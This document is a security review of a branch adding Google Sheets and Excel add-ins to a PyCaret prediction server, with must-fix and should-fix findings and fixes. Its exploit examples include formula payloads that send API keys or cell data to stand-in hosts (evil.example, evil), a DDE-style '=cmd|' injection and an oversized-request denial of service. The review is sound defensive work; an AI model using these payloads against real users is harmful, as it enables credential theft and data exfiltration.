# Security review: Sheets / Excel integration (feat/studio-v2-sheets)

Read-only review of `git diff main...HEAD`. Paths are relative to
`pycaret/.worktrees/sv2-sheets/`. S = `services/api/pycaret_server`,
A = `S/integrations/assets`. Verdict: **CHANGES**.

## MUST-FIX

### M1. API key is sent to any attacker-chosen https URL (Excel and Sheets)
- `A/excel/functions.js:121-124` and `A/sheets/Code.gs:97-100`: if the first argument
  of the formula starts with `https://` and ends in `/predict`, it is used as is.
  `functions.js:192-201` / `Code.gs:221-226` then attach `X-API-Key` to that request.
- Excel: the key lives in `OfficeRuntime.storage` (`functions.js:58,85`, `taskpane.js:63`),
  which is per add-in and per user, so shared by every workbook the user opens.
- Exploit (Excel): attacker mails a workbook with
  `=MLFLOW.PREDECIR("https://evil.example/predict", A1:C5)`. The victim opens it, the
  add-in recalculates, and evil.example receives the victim's `pck_...` key in
  `X-API-Key` (predict or write scope, valid on the victim's workspace).
- Exploit (Sheets): any editor of a shared sheet changes the endpoint argument; the next
  collaborator whose session recalculates sends their `getUserProperties` key to the
  attacker.
- Fix: for absolute URLs require the origin to equal the configured base URL
  (storage/property or `MLFLOW_DEFAULTS.baseUrl`); otherwise send no key, or refuse.
  Add a test with a foreign host.

### M2. Spreadsheet formula injection in the downloaded sample sheet
- `S/integrations/__init__.py:249-250` (`ws.append(columns)`, `ws.append([example...])`):
  openpyxl stores any string starting with `=` as a formula. Headers and `sample_row`
  come from the dataset (`api/deployments.py:792-801`, `api/runs.py:660-664`).
- `__init__.py:231-237` CSV: no neutralisation of cells beginning `= + - @ \t \r`.
- Exploit: attacker shares or hosts a CSV whose header is
  `=HYPERLINK("https://evil/?"&A2,"x")` (or a cell value `@SUM(...)`/`=cmd|...`). A
  workspace member imports it from a public link, trains, deploys, downloads
  `/deployments/{id}/sheet-template`; Excel executes the formula when opened
  (data exfil, DDE prompt).
- Fix: prefix `'` (and set the cell to text/`data_type="s"`) for any string whose first
  char is in `= + - @ \t \r`, in both CSV and XLSX; keep real numbers numeric.

### M3. Unbounded request amplification on the new columnar body (anonymous on public deployments)
- `S/api/deployments.py:1077-1088` builds the whole `rows` list; `S/row_mapping.py:368-404`
  caps rows (5000) and columns (500) but not cells, and keeps every unmatched header as a
  key. nginx allows 8 MB (`infra/docker/nginx.ui.conf:29`); the body is fully parsed
  (`payload: dict`, plus the audit middleware, `audit.py:228-239`) before any auth.
- Exploit: anonymous POST to a `public` deployment with 5000 x 500 cells of `0`
  (about 5 MB): 2.5M dict entries plus a DataFrame, hundreds of MB on a small shared VPS.
  The rate limit counts requests (60/min/IP, `deployments.py:1000-1007`), not size.
  The existing `{"rows": ...}` path has no row cap at all.
- Fix: cap total cells (for example rows x columns <= 100k), and when `expected` is
  known drop unmatched columns before materialising rows (still report them in
  `ignored_columns`). Consider a body limit middleware on predict paths (like
  `ingest_limit.py`) of 1-2 MB, and a row cap on the `rows` path.

## SHOULD-FIX

- S1. Add-in is served from the app origin with no CSP/frame headers.
  `S/api/integrations.py:136-149` returns `taskpane.html`; the nginx `/api/` location has
  no CSP/X-Frame-Options (those exist only for `/`, `nginx.ui.conf:160-168`). The SPA keeps
  the refresh token in `localStorage` (`pycaret.refresh_token`, same origin), and the
  task pane loads third-party `office.js` (`taskpane.html:7`, no SRI possible). Any future
  XSS or CDN compromise there steals sessions. No sink exists today (taskpane.js uses
  `textContent`/`.value` only, `taskpane.js:48-52`; the Code.gs sidebar likewise), and
  `_defaults_line` (`__init__.py:188-191`) is injection safe (json.dumps escapes quotes
  and newlines, `</` is escaped). Fix: send a CSP on the add-in assets
  (`default-src 'self'; script-src 'self' https://appsforoffice.microsoft.com; ...`), or
  better serve them from a separate origin.
- S2. Error text from the server is rendered into cells (`functions.js:178-181`,
  `Code.gs:196,206`) and for members `prediction failed: {exc}` carries raw exception text
  (`deployments.py:1155-1160`). A sheet shared with non-members shows internals (paths,
  pandas messages, sample values). Return a coded, generic message; keep details in logs.
- S3. Public-mode limit is per IP and deployment (`deployments.py:1000-1007`) and Apps
  Script calls come from shared Google egress IPs: one abuser can lock all Sheets users
  out of a public deployment (and a 5000-row sheet needs 10 requests, so one
  recalculation burns a sixth of the minute budget). Count rows, or lift limits for keyed
  callers; the per-key limit exists (`ratelimit.py:404`), document its value.
- S4. `sheets_kit` sets no `Cache-Control` (`api/integrations.py:43-81`); add
  `private, no-store`. Both kit and template routes load the dataset
  (`_deployment_schema`) on every call with no limit; add a cheap per-user limit.
- S5. Caches ignore identity: Apps Script `CacheService.getScriptCache()`
  (`Code.gs:265`) is shared by all users of the script and the key is
  `hash(url|headers|cells)` (`Code.gs:163-167`), so a user with no valid key gets
  cached outputs for rows they can already guess (oracle). The Excel cache is shared
  across workbooks (`functions.js:60-64`). Use `getUserCache()` and add a key fingerprint.
- S6. `PredictCorsMiddleware` (`predict_cors.py:70-74`) opens a DB session per request
  carrying an `Origin` header before any rate limit; cheap amplification from any page.
  Cache the auth mode briefly.
- S7. `Code.gs:87` falls back to Script Properties (visible to every editor of the
  script) for the key; nothing writes it, so drop the fallback.
- S8. Manifest requests `ReadWriteDocument` (`manifest.xml:103`) though nothing touches the
  document; use the minimum. `_base()` (`api/integrations.py:38-40`) falls back to
  `request.base_url` (Host header) when `PYCARET_PUBLIC_URL` is unset: make prod refuse
  to serve the manifest without it.
- S9. The base-URL field accepts any https host (`taskpane.js:62`, `Code.gs:384`); after
  M1 this is the remaining way to redirect the key, so show the host next to the key and
  warn when it is not the mlflow address.

## Checked and OK
- Kit/template routes: `CurrentUser` + `_require_access` on the deployment's workspace
  (`api/integrations.py:56-57,101-102`); API keys need `read` (method rule), a predict-only
  key cannot fetch them. No secret in the kit: only slug, base URL, column names,
  formulas. The prefilled script cannot be broken out of (see S1 note).
- Asset route: dict allowlist (`__init__.py:173-178,200-201`) and `icon-(\d+)\.png`
  fullmatch with a size allowlist; `{name}` cannot contain `/`; no filesystem path is
  built from input. Content types correct, `nosniff` set, coded 404.
- CORS: wildcard origin only on predict routes, `Allow-Credentials` stripped
  (`predict_cors.py:96-103`), `Authorization` not in allowed headers, add-in uses
  `credentials: 'omit'`; a JSON content type forces a preflight. Global CORS (with
  credentials) applies only to configured origins. Kit/template/asset routes are not
  wildcard.
- Header mapping: exact, then normalised, then compact; two headers resolving to one model
  column raise 422 (`row_mapping.py:380-394`); duplicate and blank headers handled.
  Where the model itself has two near-identical names the first wins consistently (minor).
  `rows` takes precedence over `columns`.
- Returned values: predictions come back from custom functions as values, not evaluated
  as formulas in Sheets or Excel (residual: paste-as-values of label text starting with
  `=`; low).
- The key travels only in headers, never URLs; the task pane is write-only for it; the
  audit log scrubs payload keys.
- Per-key rate limit exists on the API-key path (`ratelimit.py:404-425`).
